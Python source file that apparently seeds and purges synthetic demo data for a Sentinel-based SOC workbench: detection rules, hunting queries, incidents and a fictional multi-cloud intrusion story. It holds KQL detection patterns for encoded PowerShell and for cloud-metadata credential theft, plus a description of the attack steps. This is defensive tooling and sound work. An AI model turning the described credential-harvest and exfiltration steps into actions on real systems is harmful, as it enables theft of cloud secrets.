            "name": "rule-okta-sso-role-elevation",
            "display_name": "Okta SSO SuperAdmin Role Elevation & MFA Policy Bypass",
            "description": "Alerts on Okta super-admin privilege grants or MFA factor policy downgrades in Okta_CL (broken: Okta_CL connector deprecated with 0 rows).",
            "severity": "High",
            "enabled": True,
            "query": (
                "Okta_CL\n"
                "| where TimeGenerated > ago(1h)\n"
                "| where eventType_s in ('user.account.privilege.grant', 'policy.lifecycle.deactivate') "
                "and outcome_result_s == 'SUCCESS'"
            ),
            "query_frequency": "PT15M",
            "query_period": "PT1H",
            "tactics": ["PrivilegeEscalation", "DefenseEvasion"],
            "techniques": ["T1548", "T1556"],
            "tables_referenced": ["Okta_CL"],
            "false_positive_count_30d": 0,
            "true_positive_count_30d": 0,
        },
        {
            "id": f"{base_arm}/rule-powershell-encoded-disabled",
            "name": "rule-powershell-encoded",
            "display_name": "Encoded PowerShell Execution on Jump Hosts",
            "description": "Detects PowerShell -EncodedCommand / hidden window execution on jump hosts (currently disabled).",
            "severity": "Medium",
            "enabled": False,
            "query": (
                "DeviceProcessEvents\n"
                "| where FileName =~ 'powershell.exe' and ProcessCommandLine has_any ('-enc', 'Hidden')"
            ),
            "query_frequency": "PT30M",
            "query_period": "PT1H",
            "tactics": ["Execution"],
            "techniques": ["T1059.001"],
            "tables_referenced": ["DeviceProcessEvents"],
            "false_positive_count_30d": 0,
            "true_positive_count_30d": 0,
        },
    ]


def list_demo_hunting_queries() -> list[dict[str, Any]]:
    """Synthetic saved Sentinel Hunting Queries (`savedSearches`) for FinOps set-difference."""
    return [
        {
            "id": "hunt-aws-vpc-port-probe",
            "display_name": "AWS VPC Flow Rejected Port Sweep Hunt",
            "query": (
                "AWSVPCFlow\n"
                "| where TimeGenerated > ago(7d) and Action == 'REJECT'\n"
                "| summarize Probes=count(), Ports=dcount(DstPortNumber) by SrcIpAddr, DstIpAddr"
            ),
        },
        {
            "id": "hunt-aad-noninteractive-token-replay",
            "display_name": "Entra Non-Interactive CLI Token Replay Hunt",
            "query": (
                "AADNonInteractiveUserSignInLogs\n"
                "| where TimeGenerated > ago(7d) and ConditionalAccessStatus == 'notApplied'\n"
                "| summarize Hits=count() by UserPrincipalName, IPAddress, AppDisplayName"
            ),
        },
        {
            "id": "hunt-ueba-high-priority",
            "display_name": "UEBA High Investigation Priority Entities",
            "query": (
                "BehaviorAnalytics\n"
                "| where TimeGenerated > ago(14d) and InvestigationPriority >= 6\n"
                "| project TimeGenerated, UserPrincipalName, SourceIPAddress, InvestigationPriority"
            ),
        },
        {
            "id": "hunt-guardduty-unusual-findings",
            "display_name": "AWS GuardDuty High-Severity Findings Correlation",
            "query": (
                "AWSGuardDuty\n"
                "| where TimeGenerated > ago(14d) and Severity >= 7.0\n"
                "| project TimeGenerated, ActivityType, InstanceId, RemoteIpAddress, UserIdentityArn"
            ),
        },
        {
            "id": "hunt-gcp-sakey-and-k8s-exec",
            "display_name": "Cross-Cloud GCP Service Account Key & Kubernetes Pod Exec Hunt",
            "query": (
                "GCPAuditLogs\n"
                "| where TimeGenerated > ago(14d) and MethodName has 'CreateServiceAccountKey'\n"
                "| union (KubernetesAudit_CL | where Verb_s == 'create' and Resource_s == 'pods/exec')"
            ),
        },
        {
            "id": "hunt-endpoint-registry-syslog-persistence",
            "display_name": "Endpoint Registry Run-Key, Syslog & CloudApp Persistence Hunt",
            "query": (
                "DeviceRegistryEvents\n"
                "| where RegistryKey has 'CurrentVersion\\\\Run'\n"
                "| union (Syslog | where SeverityLevel in ('warning', 'err'))\n"
                "| union (CloudAppEvents | where IsAnonymousProxy == true)\n"
                "| union (AADServicePrincipalSignInLogs | where ResultType == '0')"
            ),
        },
        {
            "id": "hunt-multi-edr-sap-sailpoint",
            "display_name": "Multi-EDR (SentinelOne), SAP BTP & SailPoint Identity Governance Hunt",
            "query": (
                "SentinelOneActivities_CL\n"
                "| union (SentinelOneThreats_CL | where ConfidenceLevel_s == 'malicious')\n"
                "| union (SAPBTPAuditLog_CL | where Severity_s == 'High')\n"
                "| union (SailPointISC_Events_CL | where Status_s == 'Passed')"
            ),
        },
    ]


def _read_state() -> dict[str, Any]:
    raw = jsonstore.read_json(_STATE_PATH, {"tenants": {}})
    return raw if isinstance(raw, dict) else {"tenants": {}}


def _parse_iso_dt(value: Any, default: datetime) -> datetime:
    raw = str(value or "").strip()
    if not raw:
        return default
    try:
        return datetime.fromisoformat(raw.replace("Z", "+00:00"))
    except ValueError:
        return default


def build_demo_schema_records() -> list[dict[str, Any]]:
    """Build normalized schema records (with column roles) for ``contoso-global-sec-ws``."""
    from app.sentinel_mcp.schema_index import classify_column_role

    now_dt = datetime.now(timezone.utc)
    dataset = build_demo_dataset(now_dt)
    records: list[dict[str, Any]] = []
    for table_name, meta in DEMO_TABLE_METADATA.items():
        rows = dataset.get(table_name) or []
        last_dt = now_dt
        if rows:
            ts_vals = [
                _parse_iso_dt(r.get("TimeGenerated"), now_dt)
                for r in rows
                if r.get("TimeGenerated")
            ]
            if ts_vals:
                last_dt = max(ts_vals)
        cols = [
            {
                "name": col_name,
                "type": col_type,
                "role": classify_column_role(col_name, col_type),
            }
            for col_name, col_type in meta["columns"]
        ]
        records.append({
            "workspace_id": DEMO_WORKSPACE_ID,
            "table_name": table_name,
            "plan": meta["plan"],
            "retention_days": int(meta["retention_days"]),
            "total_gb_14d": round(float(meta["daily_gb"]) * 14.0, 3),
            "last_ingested_at": last_dt,
            "is_asim_parser": bool(meta.get("is_asim_parser", table_name.startswith("_Im_"))),
            "columns_json": cols,
            "sample_dynamic_keys_json": dict(meta.get("sample_dynamic_keys") or {}),
            "indexed_at": now_dt,
        })
    return records


def build_demo_incident_cache_records(tenant_id: str = "default") -> list[dict[str, Any]]:
    """Build ``SentinelIncidentCache`` row dicts from the synthetic dataset."""
    now_dt = datetime.now(timezone.utc)
    dataset = build_demo_dataset(now_dt)
    alerts_by_id = {a["SystemAlertId"]: a for a in dataset["SecurityAlert"]}
    watchlists = dataset["Watchlist"]
    wl_keys = {str(w["SearchKey"]).lower(): w["WatchlistAlias"] for w in watchlists}

    out: list[dict[str, Any]] = []
    for inc in dataset["SecurityIncident"]:
        inc_num = int(inc["IncidentNumber"])
        linked_alerts = [alerts_by_id[aid] for aid in (inc.get("AlertIds") or []) if aid in alerts_by_id]
        entities: list[dict[str, Any]] = []
        wl_tags: list[str] = []
        for al in linked_alerts:
            for ent in al.get("Entities") or []:
                if ent not in entities:
                    entities.append(ent)
                for candidate_val in (
                    ent.get("Address"),
                    ent.get("UserPrincipalName"),
                    ent.get("HostName"),
                    ent.get("ResourceId"),
                ):
                    if candidate_val and str(candidate_val).lower() in wl_keys:
                        alias = wl_keys[str(candidate_val).lower()]
                        if alias not in wl_tags:
                            wl_tags.append(alias)
        add = inc.get("AdditionalData") or {}
        owner = inc.get("Owner") or {}
        sev = str(inc.get("Severity") or "Medium")
        if inc_num == 4825:
            score = 96
        elif inc_num == 4821:
            score = 95
        elif inc_num == 4824:
            score = 80
        elif inc_num == 4823:
            score = 75
        elif inc_num == 4817:
            score = 65
        elif inc_num == 4792:
            score = 60
        elif inc_num == 4740:
            score = 45
        elif inc_num == 4822:
            score = 40
        elif inc_num in (4819, 4814):
            score = 25
        elif inc_num == 4818:
            score = 10
        elif str(inc.get("Title") or "") == "Suspicious AWS S3 Enumeration":
            score = 0
        else:
            score = 45 if sev == "High" else (25 if sev == "Medium" else 10)
        raw_labels = inc.get("Labels") or []
        label_names: list[str] = []
        for lb in raw_labels:
            s_lb = str(lb.get("labelName") if isinstance(lb, dict) else lb).strip()
            if s_lb and s_lb not in label_names:
                label_names.append(s_lb)
        alert_products: list[str] = []
        for al in linked_alerts:
            p = str(al.get("ProductName") or al.get("ProviderName") or "").strip()
            if p and p not in alert_products:
                alert_products.append(p)
        demo_comments: list[dict[str, Any]] = []
        if inc_num == 4821:
            demo_comments = [
                {
                    "id": "demo-c-4821-2",
                    "message": "Microsoft Sentinel Playbook **SAW-TI-Enrich-And-Tag** confirmed `185.220.101.42` is an active Tor exit node matching AbuseIPDB (100% confidence) and correlated 3 downstream stages (Key Vault secret read → Finance-JumpBox-01 encoded PowerShell → AWS S3 bulk exfiltration).",
                    "created_time_utc": inc.get("LastModifiedTime"),
                    "author_name": "LogicApp-TI-Enricher",
                    "author_upn": "playbook-saw-ti@contoso-sec.com",
                },
                {
                    "id": "demo-c-4821-1",
                    "message": "Initial Tier-2 triage started: `sarah.chen@contoso-sec.com` is listed in `VIPUsers` watchlist. Escalating to War Room and pending Entra session revocation + MDE host isolation.",
                    "created_time_utc": inc.get("CreatedTime"),
                    "author_name": "Alex Rivera (SOC Lead)",
                    "author_upn": "alex.rivera@contoso-sec.com",
                },
            ]
        elif inc_num == 4817:
            demo_comments = [
                {
                    "id": "demo-c-4817-1",
                    "message": "Closed as **TruePositive - SuspiciousActivity** after confirming credential stuffing wave from `185.220.101.42` was mitigated via Conditional Access block policy.",
                    "created_time_utc": inc.get("ClosedTime") or inc.get("LastModifiedTime"),
                    "author_name": "Priya Patel (Tier-2 SOC)",
                    "author_upn": "priya.patel@contoso-sec.com",
                },
            ]
        meta_json = {
            "classification_reason": inc.get("ClassificationReason") or None,
            "classification_comment": inc.get("ClassificationComment") or None,
            "assigned_to": owner.get("assignedTo") or None,
            "owner_email": owner.get("userPrincipalName") or None,
            "provider_name": str(add.get("providerName") or "Microsoft XDR"),
            "provider_incident_id": str(inc_num),
            "incident_url": f"https://portal.azure.com/#blade/Microsoft_Azure_Security_Insights/Incident/id/{inc_num}",
            "provider_incident_url": f"https://security.microsoft.com/incidents/{inc_num}",
            "alert_product_names": alert_products or ["Microsoft Defender XDR", "Microsoft Sentinel"],
            "comments_count": len(demo_comments),
            "bookmarks_count": int(add.get("bookmarksCount") or 0),
            "labels": label_names,
            "comments": demo_comments,
            "tasks": [],
            "first_activity_utc": inc.get("FirstActivityTime") or inc.get("CreatedTime"),
            "last_activity_utc": inc.get("LastActivityTime") or inc.get("LastModifiedTime"),
            "closed_time_utc": inc.get("ClosedTime") or None,
            "modified_by": owner.get("assignedTo") or "Sentinel Automation",
        }
        out.append({
            "tenant_id": tenant_id or "default",
            "workspace_id": DEMO_WORKSPACE_ID,
            "workspace_name": DEMO_WORKSPACE_NAME,
            "incident_number": inc_num,
            "incident_arm_id": (
                f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/{DEMO_RESOURCE_GROUP}"
                f"/providers/Microsoft.OperationalInsights/workspaces/{DEMO_WORKSPACE_ID}"
                f"/providers/Microsoft.SecurityInsights/incidents/{inc['IncidentName']}"
            ),
            "etag": f'"{inc_num}-v1"',
            "title": inc["Title"],
            "description": inc["Description"],
            "severity": sev,
            "status": inc["Status"],
            "classification": inc.get("Classification") or None,
            "owner_upn": owner.get("userPrincipalName") or None,
            "alert_count": int(add.get("alertsCount") or max(1, len(linked_alerts))),
            "entities_json": entities,
            "alerts_json": linked_alerts,
            "mitre_tactics_json": list(add.get("tactics") or []),
            "mitre_techniques_json": list(add.get("techniques") or []),
            "watchlist_tags_json": wl_tags,
            "metadata_json": meta_json,
            "ai_triage_score": score,
            "ai_summary": inc["Description"],
            "created_time_utc": _parse_iso_dt(inc.get("CreatedTime"), now_dt),
            "last_modified_utc": _parse_iso_dt(inc.get("LastModifiedTime"), now_dt),
            "synced_at": now_dt,
        })
    return out


def _delete_demo_incident_blobs(relpaths: list[str]) -> None:
    if not relpaths:
        return
    try:
        from app.cases.hub import incident_files_root

        root = incident_files_root().resolve()
        for rel in relpaths:
            if not rel:
                continue
            cand = (root / str(rel)).resolve()
            if root in cand.parents and cand.is_file():
                cand.unlink(missing_ok=True)
    except Exception:  # noqa: BLE001
        pass


async def purge_demo_db_records_async(
    session: Any,
    tenant_id: str = "default",
    *,
    extra_evidence_ids: list[str] | None = None,
) -> dict[str, int]:
    """Delete all DB rows scoped to ``contoso-global-sec-ws`` on an ``AsyncSession``."""
    from sqlalchemy import and_, delete, or_, select

    from app.models import (
        Approval,
        AttackGraphRecord,
        Case,
        CaseEvent,
        Chat,
        ConnectorHealthRun,
        FinOpsSnapshot,
        IncidentFile,
        IncidentQuery,
        Message,
        MitreCoverageRun,
        RecentItem,
        RuleBacktestRun,
        RuleTuningProposal,
        SentinelIncidentCache,
        SoarAction,
        ToolCall,
        Usage,
        WarRoomRun,
        WorkspaceTableSchema,
    )

    tid = tenant_id or "default"
    counts: dict[str, int] = {}

    res_s = await session.execute(
        delete(WorkspaceTableSchema).where(WorkspaceTableSchema.workspace_id == DEMO_WORKSPACE_ID)
    )
    counts["schemas"] = int(res_s.rowcount or 0)

    res_i = await session.execute(
        delete(SentinelIncidentCache).where(SentinelIncidentCache.workspace_id == DEMO_WORKSPACE_ID)
    )
    counts["incidents"] = int(res_i.rowcount or 0)

    demo_warroom_ids = list(
        (
            await session.execute(
                select(WarRoomRun.id).where(WarRoomRun.workspace_id == DEMO_WORKSPACE_ID)
            )
        ).scalars().all()
    )
    res_wr = await session.execute(
        delete(WarRoomRun).where(WarRoomRun.workspace_id == DEMO_WORKSPACE_ID)
    )
    counts["warroom_runs"] = int(res_wr.rowcount or 0)

    demo_graph_ids = list(
        (
            await session.execute(
                select(AttackGraphRecord.id).where(AttackGraphRecord.workspace_id == DEMO_WORKSPACE_ID)
            )
        ).scalars().all()
    )
    res_ag = await session.execute(
        delete(AttackGraphRecord).where(AttackGraphRecord.workspace_id == DEMO_WORKSPACE_ID)
    )
    counts["attack_graphs"] = int(res_ag.rowcount or 0)

    res_cov = await session.execute(
        delete(MitreCoverageRun).where(MitreCoverageRun.workspace_id == DEMO_WORKSPACE_ID)
    )
    counts["coverage_runs"] = int(res_cov.rowcount or 0)

    res_bt = await session.execute(
        delete(RuleBacktestRun).where(RuleBacktestRun.workspace_id == DEMO_WORKSPACE_ID)
    )
    counts["backtest_runs"] = int(res_bt.rowcount or 0)

    res_fin = await session.execute(
        delete(FinOpsSnapshot).where(FinOpsSnapshot.workspace_id == DEMO_WORKSPACE_ID)
    )
    counts["finops_snapshots"] = int(res_fin.rowcount or 0)

    res_ch = await session.execute(
        delete(ConnectorHealthRun).where(ConnectorHealthRun.workspace_id == DEMO_WORKSPACE_ID)
    )
    counts["connector_health_runs"] = int(res_ch.rowcount or 0)

    res_rt = await session.execute(
        delete(RuleTuningProposal).where(RuleTuningProposal.workspace_id == DEMO_WORKSPACE_ID)
    )
    counts["rule_tuning_proposals"] = int(res_rt.rowcount or 0)

    soar_tc_ids = [
        tc_id
        for tc_id in (
            await session.execute(
                select(SoarAction.tool_call_id).where(
                    SoarAction.workspace_id == DEMO_WORKSPACE_ID,
                    SoarAction.tool_call_id.is_not(None),
                )
            )
        ).scalars().all()
        if tc_id
    ]
    if soar_tc_ids:
        await session.execute(delete(Approval).where(Approval.tool_call_id.in_(soar_tc_ids)))
        await session.execute(delete(ToolCall).where(ToolCall.id.in_(soar_tc_ids)))
    res_soar = await session.execute(
        delete(SoarAction).where(SoarAction.workspace_id == DEMO_WORKSPACE_ID)
    )
    counts["soar_actions"] = int(res_soar.rowcount or 0)

    demo_case_ids = list(
        (
            await session.execute(
                select(Case.id).where(Case.workspace_id == DEMO_WORKSPACE_ID)
            )
        ).scalars().all()
    )
    if demo_case_ids:
        relpaths = list(
            (
                await session.execute(
                    select(IncidentFile.storage_relpath).where(IncidentFile.case_id.in_(demo_case_ids))
                )
            ).scalars().all()
        )
        _delete_demo_incident_blobs(relpaths)
        await session.execute(delete(IncidentFile).where(IncidentFile.case_id.in_(demo_case_ids)))
        await session.execute(delete(IncidentQuery).where(IncidentQuery.case_id.in_(demo_case_ids)))
        await session.execute(delete(CaseEvent).where(CaseEvent.case_id.in_(demo_case_ids)))
        await session.execute(delete(Case).where(Case.id.in_(demo_case_ids)))
    counts["cases"] = len(demo_case_ids)

    chat_conds = [
        Chat.workspace_id == DEMO_WORKSPACE_ID,
        Chat.connection_id == DEMO_WORKSPACE_ID,
    ]
    if demo_case_ids:
        chat_conds.append(Chat.case_id.in_(demo_case_ids))
    demo_chat_ids = list(
        (
            await session.execute(
                select(Chat.id).where(
                    Chat.tenant_id.in_((tid, "default")),
                    or_(*chat_conds),
                )
            )
        ).scalars().all()
    )
    if demo_chat_ids:
        chat_tc_ids = list(
            (
                await session.execute(
                    select(ToolCall.id).where(ToolCall.chat_id.in_(demo_chat_ids))
                )
            ).scalars().all()
        )
        if chat_tc_ids:
            await session.execute(delete(Approval).where(Approval.tool_call_id.in_(chat_tc_ids)))
        await session.execute(delete(ToolCall).where(ToolCall.chat_id.in_(demo_chat_ids)))
        await session.execute(delete(Usage).where(Usage.chat_id.in_(demo_chat_ids)))
        await session.execute(delete(Message).where(Message.chat_id.in_(demo_chat_ids)))
        await session.execute(delete(Chat).where(Chat.id.in_(demo_chat_ids)))
    counts["chats"] = len(demo_chat_ids)

    recent_conds = [
        RecentItem.workspace_id == DEMO_WORKSPACE_ID,
        RecentItem.connection_id == DEMO_WORKSPACE_ID,
        RecentItem.route.contains(DEMO_WORKSPACE_ID),
    ]
    if demo_chat_ids:
        recent_conds.append(and_(RecentItem.kind == "chat", RecentItem.item_key.in_(demo_chat_ids)))
    if demo_case_ids:
        recent_conds.append(and_(RecentItem.kind == "case", RecentItem.item_key.in_(demo_case_ids)))
    if demo_warroom_ids:
        recent_conds.append(and_(RecentItem.kind == "warroom", RecentItem.item_key.in_(demo_warroom_ids)))
    if demo_graph_ids:
        recent_conds.append(and_(RecentItem.kind.in_(("graph", "attack-graph")), RecentItem.item_key.in_(demo_graph_ids)))
    if extra_evidence_ids:
        recent_conds.append(and_(RecentItem.kind == "evidence", RecentItem.item_key.in_(extra_evidence_ids)))

    from app.models import FolderWorkspace, FolderWorkspaceFile, FolderWorkspaceFileVersion
    from sqlalchemy import update as _sql_update

    demo_fw_ids = list(
        (
            await session.execute(
                select(FolderWorkspace.id).where(
                    FolderWorkspace.tenant_id.in_((tid, "default")),
                    or_(
                        FolderWorkspace.is_demo.is_(True),
                        FolderWorkspace.sentinel_workspace_id == DEMO_WORKSPACE_ID,
                    ),
                )
            )
        ).scalars().all()
    )
    if demo_fw_ids:
        await session.execute(
            _sql_update(Chat).where(Chat.folder_workspace_id.in_(demo_fw_ids)).values(folder_workspace_id=None)
        )
        await session.execute(
            delete(FolderWorkspaceFileVersion).where(FolderWorkspaceFileVersion.workspace_id.in_(demo_fw_ids))
        )
        await session.execute(
            delete(FolderWorkspaceFile).where(FolderWorkspaceFile.workspace_id.in_(demo_fw_ids))
        )
        await session.execute(delete(FolderWorkspace).where(FolderWorkspace.id.in_(demo_fw_ids)))
    counts["folder_workspaces"] = len(demo_fw_ids)

    res_ri = await session.execute(
        delete(RecentItem).where(
            RecentItem.tenant_id.in_((tid, "default")),
            or_(*recent_conds),
        )
    )
    counts["recent_items"] = int(res_ri.rowcount or 0)
    return counts


async def seed_demo_db_records_async(
    session: Any,
    tenant_id: str = "default",
) -> dict[str, int]:
    """Refresh ``WorkspaceTableSchema`` and ``SentinelIncidentCache`` demo rows on an ``AsyncSession``."""
    from sqlalchemy import delete

    from app.models import SentinelIncidentCache, WorkspaceTableSchema

    await session.execute(
        delete(WorkspaceTableSchema).where(WorkspaceTableSchema.workspace_id == DEMO_WORKSPACE_ID)
    )
    await session.execute(
        delete(SentinelIncidentCache).where(SentinelIncidentCache.workspace_id == DEMO_WORKSPACE_ID)
    )
    schemas = build_demo_schema_records()
    for rec in schemas:
        session.add(WorkspaceTableSchema(**rec))
    incidents = build_demo_incident_cache_records(tenant_id)
    for inc in incidents:
        session.add(SentinelIncidentCache(**inc))
    return {"schemas": len(schemas), "incidents": len(incidents)}


async def seed_demo_workbench_artifacts_async(
    db: Any,
    tenant_id: str = "default",
    *,
    actor_id: str = "dev-user",
    actor_email: str = "dev@example.com",
) -> dict[str, int]:
    """Populate showcase artifacts across every SAW surface for ``contoso-global-sec-ws``.

    Idempotent: clears any prior ``contoso-global-sec-ws`` operational rows first (leaving
    the freshly seeded schemas & incident cache in place), then generates deterministic
    Proactive SOC snapshots, a 6-specialist War Room run + Attack Graphs, a promoted Case
    Workspace with saved KQL playbooks, 2 showcase Hunt Chats (with tables, Mermaid
    diagrams, KQL activity cards, and persisted Follow-up Leads), SOAR actions, and an
    Insight Pack shift briefing. All rows carry ``workspace_id == DEMO_WORKSPACE_ID`` so
    ``purge_demo_db_records_async`` removes 100% of them on Demo Unload.
    """
    import uuid as _uuid

    from sqlalchemy import delete, or_, select

    from app.attack_graph.builder import build_attack_graph
    from app.auth.permissions import SYSTEM_ROLES
    from app.coverage.service import scan_mitre_coverage
    from app.core.security import Principal
    from app.finops.service import analyze_finops
    from app.health.service import check_connector_health
    from app.incidents.service import promote_to_case
    from app.insights import runs as insight_runs
    from app.models import (
        Approval,
        AttackGraphRecord,
        Case,
        CaseEvent,
        Chat,
        ConnectorHealthRun,
        FinOpsSnapshot,
        IncidentFile,
        IncidentQuery,
        Message,
        MitreCoverageRun,
        RuleTuningProposal,
        SoarAction,
        ToolCall,
        Usage,
        WarRoomRun,
    )
    from app.response.service import approve_action, propose_action
    from app.tuning.service import analyze_noisy_rules
    from app.warroom.orchestrator import run_warroom

    tid = tenant_id or "default"
    now_dt = datetime.now(timezone.utc)
    counts: dict[str, int] = {}

    # 0. Clear prior demo workbench rows idempotently (keeping schemas + incident_cache)
    await db.execute(delete(WarRoomRun).where(WarRoomRun.workspace_id == DEMO_WORKSPACE_ID))
    await db.execute(delete(AttackGraphRecord).where(AttackGraphRecord.workspace_id == DEMO_WORKSPACE_ID))
    await db.execute(delete(MitreCoverageRun).where(MitreCoverageRun.workspace_id == DEMO_WORKSPACE_ID))
    await db.execute(delete(FinOpsSnapshot).where(FinOpsSnapshot.workspace_id == DEMO_WORKSPACE_ID))
    await db.execute(delete(ConnectorHealthRun).where(ConnectorHealthRun.workspace_id == DEMO_WORKSPACE_ID))
    await db.execute(delete(RuleTuningProposal).where(RuleTuningProposal.workspace_id == DEMO_WORKSPACE_ID))
    await db.execute(delete(SoarAction).where(SoarAction.workspace_id == DEMO_WORKSPACE_ID))

    prior_case_ids = list(
        (await db.execute(select(Case.id).where(Case.workspace_id == DEMO_WORKSPACE_ID))).scalars().all()
    )
    if prior_case_ids:
        await db.execute(delete(IncidentFile).where(IncidentFile.case_id.in_(prior_case_ids)))
        await db.execute(delete(IncidentQuery).where(IncidentQuery.case_id.in_(prior_case_ids)))
        await db.execute(delete(CaseEvent).where(CaseEvent.case_id.in_(prior_case_ids)))
        await db.execute(delete(Case).where(Case.id.in_(prior_case_ids)))

    prior_chat_conds = [
        Chat.workspace_id == DEMO_WORKSPACE_ID,
        Chat.connection_id == DEMO_WORKSPACE_ID,
    ]
    if prior_case_ids:
        prior_chat_conds.append(Chat.case_id.in_(prior_case_ids))
    prior_chat_ids = list(
        (
            await db.execute(
                select(Chat.id).where(Chat.tenant_id.in_((tid, "default")), or_(*prior_chat_conds))
            )
        ).scalars().all()
    )
    if prior_chat_ids:
        prior_tc_ids = list(
            (await db.execute(select(ToolCall.id).where(ToolCall.chat_id.in_(prior_chat_ids)))).scalars().all()
        )
        if prior_tc_ids:
            await db.execute(delete(Approval).where(Approval.tool_call_id.in_(prior_tc_ids)))
        await db.execute(delete(ToolCall).where(ToolCall.chat_id.in_(prior_chat_ids)))
        await db.execute(delete(Usage).where(Usage.chat_id.in_(prior_chat_ids)))
        await db.execute(delete(Message).where(Message.chat_id.in_(prior_chat_ids)))
        await db.execute(delete(Chat).where(Chat.id.in_(prior_chat_ids)))
    await db.commit()

    all_perms = frozenset().union(*(frozenset(r[2]) for r in SYSTEM_ROLES))
    seed_principal = Principal(
        subject=actor_id or "dev-user",
        email=actor_email or "dev@example.com",
        tenant_id=tid,
        role="admin",
        permissions=all_perms,
    )
    commander_principal = Principal(
        subject="demo-soc-commander",
        email="soc-commander@contoso.com",
        tenant_id=tid,
        role="soc_commander",
        permissions=all_perms,
    )

    # 1. Promote Incident #4821 to a Forensic Case Workspace + Saved KQL Playbooks
    demo_case = await promote_to_case(db, seed_principal, DEMO_WORKSPACE_ID, 4821)
    demo_case.status = "investigating"
    demo_case.assignee = actor_email or "soc-lead@contoso.com"
    db.add(
        CaseEvent(
            tenant_id=tid,
            case_id=demo_case.id,
            kind="investigation",
            actor="SOC Tier-2 Lead",
            message=(
                f"Confirmed multi-cloud pivot: {ATTACKER_IP} exploited {VICTIM_HOST} TCP/8443 -> "
                f"stole {VICTIM_ROLE_ARN} via IMDSv1 -> replayed synced credentials as {VICTIM_UPN} -> "
                f"enumerated 6 secrets in {KEYVAULT_NAME}."
            ),
            created_at=now_dt - timedelta(minutes=38),
        )
    )
    playbooks_seed = [
        (
            "EC2 IMDSv1 Credential Harvest & Outbound C2",
            "DeviceProcessEvents\n| where DeviceName == 'prod-api-worker-02' and ProcessCommandLine has '169.254.169.254'\n| project TimeGenerated, AccountName, FileName, ProcessCommandLine, InitiatingProcessFileName",
            ["DeviceProcessEvents"],
            2,
        ),
        (
            "Stolen AWS IAM Role Secrets Manager & S3 Exfiltration",
            f"AWSCloudTrail\n| where SourceIpAddress == '{ATTACKER_IP}' and UserIdentityArn has 'ProdWorkerRole'\n| project TimeGenerated, EventName, EventSource, RequestParameters",
            ["AWSCloudTrail"],
            14,
        ),
        (
            "Entra Password Spray -> Token Sign-In -> Key Vault SecretGet",
            f"AzureDiagnostics\n| where Resource == '{KEYVAULT_NAME}' and CallerIPAddress == '{ATTACKER_IP}'\n| project TimeGenerated, OperationName, identity_claim_upn_s, id_s",
            ["AzureDiagnostics"],
            7,
        ),
    ]
    for q_title, q_kql, q_tbls, q_rows in playbooks_seed:
        db.add(
            IncidentQuery(
                tenant_id=tid,
                case_id=demo_case.id,
                workspace_id=DEMO_WORKSPACE_ID,
                title=q_title,
                description="Verified Operation CloudPivot forensic evidence query.",
                language="kql",
                query_text=q_kql,
                outcome="hit",
                pinned=True,
                tags_json=["CloudPivot", "MultiCloud"],
                tables_touched_json=q_tbls,
                last_row_count=q_rows,
                last_bytes_scanned=24576,
                last_duration_ms=118,
                saved_by=seed_principal.email,
                created_at=now_dt - timedelta(minutes=30),
                updated_at=now_dt - timedelta(minutes=30),
            )
        )
    await db.commit()
    counts["cases"] = 1

    # 2. Showcase Hunt Chats (with Focus-View KQL steps, Markdown Tables, Mermaid Diagram & Follow-up Leads)
    chat1_id = str(_uuid.uuid4())
    msg1_user_id = str(_uuid.uuid4())
    msg1_asst_id = str(_uuid.uuid4())
    msg1_u2_id = str(_uuid.uuid4())
    msg1_a2_id = str(_uuid.uuid4())
    db.add(
        Chat(
            id=chat1_id,
            tenant_id=tid,
            user_id=seed_principal.subject,
            title="Operation CloudPivot — Multi-Cloud Kill Chain (#4821)",
            workspace_id=DEMO_WORKSPACE_ID,
            incident_ref="4821",
            case_id=demo_case.id,
            pinned=True,
            thinking_level="normal",
            created_at=now_dt - timedelta(minutes=44),
        )
    )
    db.add(
        Message(
            id=msg1_user_id,
            chat_id=chat1_id,
            role="user",
            content=f"Reconstruct the full multi-cloud kill chain for Incident #4821 involving {ATTACKER_IP}, {VICTIM_HOST}, and {VICTIM_UPN}. Include an IOC blast-radius table and attack flow diagram.",
            created_at=now_dt - timedelta(minutes=44),
        )
    )
    chat1_md = f"""### Executive Assessment — Confirmed True Positive (`95/100`)

External threat actor **`{ATTACKER_IP}`** (AS20473 · Amsterdam, Defender TI Confidence `94%`) executed a 5-stage cross-cloud intrusion pivoting from **AWS EC2** into **Microsoft Entra ID** and **Azure Key Vault**:

```mermaid
flowchart LR
    A["Threat Actor<br/>198.51.100.77"] -->|"TCP/8443 Exploit"| B["AWS EC2 Worker<br/>prod-api-worker-02"]
    B -->|"IMDSv1 curl"| C["IAM Role<br/>ProdWorkerRole"]
    C -->|"GetSecretValue + S3"| D["Secrets Manager &<br/>s3://contoso-customer-exports"]
    D -.->|"Synced Creds + Spray"| E["VIP Identity<br/>alex@contoso.com"]
    E -->|"SSH + SecretGet x6"| F["Azure Key Vault<br/>kv-contoso-nonprod"]
```

### Confirmed Blast-Radius Entities & Telemetry Evidence

| Stage | Plane | Entity / Indicator | Evidence Table | Key Telemetry Finding |
| :--- | :--- | :--- | :--- | :--- |
| **1. Initial Access** | AWS Network | `{ATTACKER_IP}` → `{VICTIM_AWS_IP}:8443` | `AWSVPCFlow` | `1,390` REJECT port sweeps + `30` ACCEPT sessions (`48.2 MB`) |
| **2. Credential Access** | Linux Endpoint | `{VICTIM_HOST}` (`{VICTIM_INSTANCE_ID}`) | `DeviceProcessEvents` | `java` spawned `curl http://169.254.169.254/.../ProdWorkerRole` |
| **3. Cloud Exfiltration** | AWS Control Plane | `{VICTIM_ROLE_ARN}` | `AWSCloudTrail` | `GetSecretValue` (`prod/contoso-entra-sync`) + `12` S3 `GetObject` calls |
| **4. Lateral Pivot** | Entra ID & UEBA | `{VICTIM_UPN}` *(VIPUsers)* | `SigninLogs` / `BehaviorAnalytics` | `18` `50126` failures → `1` CLI success (`ConditionalAccess: notApplied`, UEBA `8/10`) |
| **5. Secret Harvesting** | Azure Key Vault | `{KEYVAULT_NAME}` *(CrownJewelAssets)* | `AzureDiagnostics` | `SecretList` + `6` `SecretGet` reads via `{JUMP_HOST}` |

```kql
AzureDiagnostics
| where TimeGenerated > ago(6h) and Resource == "{KEYVAULT_NAME}" and CallerIPAddress == "{ATTACKER_IP}"
| summarize Operations=make_set(OperationName), SecretsRead=dcount(id_s) by identity_claim_upn_s, CallerIPAddress
```
"""
    db.add(
        Message(
            id=msg1_asst_id,
            chat_id=chat1_id,
            role="assistant",
            content=chat1_md,
            provider="demo",
            model="saw-forensic-synth",
            duration_ms=2840,
            activity_json=[
                {
                    "kind": "tool",
